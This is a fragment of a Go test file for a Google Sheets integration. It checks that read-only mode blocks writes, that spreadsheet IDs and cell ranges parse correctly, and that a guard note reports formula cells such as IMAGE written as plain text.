		}
	}
}

// TestSheetsReadOnly: with read-only on, no write tool runs.
func TestSheetsReadOnly(t *testing.T) {
	f, s := newFakeSheets(t)
	s.cfg = Config{"readOnly": true}
	for _, name := range sheetsWrites {
		if _, err := s.Call(context.Background(), name, json.RawMessage(`{"spreadsheet":"s1","sheet":"Q1","range":"Q1!A1","rows":[["a"]],"title":"x","first_row":1,"before_row":1}`)); !errors.Is(err, ErrReadOnly) {
			t.Fatalf("%s: %v", name, err)
		}
	}
	if got := f.take(); len(got) != 0 {
		t.Fatalf("requests: %v", got)
	}
}

func TestSheetsHelpers(t *testing.T) {
	for in, want := range map[string]string{
		"s1":           "s1",
		"  1AbC_d-9  ": "1AbC_d-9",
		"https://docs.google.com/spreadsheets/d/1AbC_d-9/edit#gid=0":           "1AbC_d-9",
		"https://docs.google.com/spreadsheets/d/1AbC_d-9":                      "1AbC_d-9",
		"https://docs.google.com/spreadsheets/u/1/d/1AbC_d-9/edit?usp=sharing": "1AbC_d-9",
		"http://docs.google.com/spreadsheets/d/1AbC_d-9/edit":                  "1AbC_d-9",
		"HTTPS://docs.google.com/spreadsheets/d/1AbC_d-9/edit":                 "1AbC_d-9",
		"docs.google.com/spreadsheets/d/1AbC_d-9/edit":                         "1AbC_d-9",
		"https://drive.google.com/file/d/1AbC_d-9/view":                        "1AbC_d-9",
		"https://drive.google.com/open?id=1AbC_d-9":                            "1AbC_d-9",
	} {
		raw, _ := json.Marshal(in)
		if got, err := spreadsheetID(args{"spreadsheet": raw}); err != nil || got != want {
			t.Errorf("spreadsheetID(%q) = %q, %v", in, got, err)
		}
	}
	for _, bad := range []string{"a b", "../x", "s1/values", "https://docs.google.com/spreadsheets/", "https://example.com/d/abc", "x?y"} {
		raw, _ := json.Marshal(bad)
		if got, err := spreadsheetID(args{"spreadsheet": raw}); err == nil {
			t.Errorf("spreadsheetID(%q) = %q, want an error", bad, got)
		}
	}

	type start struct {
		prefix   string
		col, row int
		ok       bool
	}
	for in, want := range map[string]start{
		"Q1!A4:C5":         {"Q1!", 0, 4, true},
		"'My tab'!B2:D3":   {"'My tab'!", 1, 2, true},
		"'It''s'!C7":       {"'It''s'!", 2, 7, true},
		"'My tab'":         {"'My tab'!", 0, 1, true},
		"Q1!B:D":           {"Q1!", 1, 1, true},
		"Q1!3:5":           {"Q1!", 0, 3, true},
		"A1:B2":            {"", 0, 1, true},
		"$AA$10":           {"", 26, 10, true},
		"Budget":           {"", 0, 0, false},
		"'unterminated!A1": {"", 0, 0, false},
		"Q1!notacell":      {"", 0, 0, false},
	} {
		p, c, r, ok := rangeStart(in)
		if (start{p, c, r, ok}) != want {
			t.Errorf("rangeStart(%q) = %q %d %d %v, want %+v", in, p, c, r, ok, want)
		}
	}
	for in, want := range map[string]int{"Q1!A2:C10": 27, "B2": 1, "'My tab'!C3:A1": 9, "Q1!A:C": -1, "Q1!2:5": -1, "'Q1'": -1, "Q1": 1, "Q1!A1:Z1000": 26000} {
		n, ok := rangeCells(in)
		if (want < 0 && ok) || (want >= 0 && (!ok || n != want)) {
			t.Errorf("rangeCells(%q) = %d %v, want %d", in, n, ok, want)
		}
	}
	for in, want := range map[string][3]string{
		"'It''s here'!A1:B2": {"It's here", "A1:B2", "true"},
		"Q1!A1":              {"Q1", "A1", "true"},
		"A1:B2":              {"", "A1:B2", "false"},
	} {
		tab, cells, ok := splitRange(in)
		if tab != want[0] || cells != want[1] || (ok != (want[2] == "true")) {
			t.Errorf("splitRange(%q) = %q %q %v", in, tab, cells, ok)
		}
	}
	if q := quoteTab("It's"); q != "'It''s'" {
		t.Fatalf("quoteTab: %s", q)
	}
	if r := fillRange("My tab", 5, [][]any{{1, 2}, {1, 2, 3}}); r != "'My tab'!A5:C6" {
		t.Fatalf("fillRange: %s", r)
	}
	if r := fillRange("", 1, [][]any{{1}}); r != "A1:A1" {
		t.Fatalf("fillRange without a tab: %s", r)
	}
	for in, want := range map[string]bool{"Q1": true, "FY24": true, "A1:C3": true, "A:C": true, "2:5": true, "Budget": false, "Jan": false, "2024": false, "My tab": false} {
		if isCells(in) != want {
			t.Errorf("isCells(%q) = %v", in, !want)
		}
	}
	for in, want := range map[string]string{"'My tab'": "My tab", " 'It''s' ": "It's", "Q1": "Q1", "'": "'", "'a'b'": "'a'b'"} {
		raw, _ := json.Marshal(in)
		if got := tabArg(args{"sheet": raw}); got != want {
			t.Errorf("tabArg(%q) = %q, want %q", in, got, want)
		}
	}
	note := guardNote([]guardedCell{{Row: 0, Col: 1, Fn: "IMAGE"}}, "a named range")
	if !strings.HasPrefix(note, "Written as text, not as formulas: row 1, cell 2 of the rows sent (IMAGE).") {
		t.Fatalf("note without a place: %s", note)
	}
	var cells []guardedCell
	for i := range 25 {
		cells = append(cells, guardedCell{Row: i, Fn: "IMAGE"})
	}
	if note := guardNote(cells, "Q1!A1"); !strings.Contains(note, "Q1!A20 (IMAGE), and 5 more.") {
		t.Fatalf("long note: %s", note)
	}
}
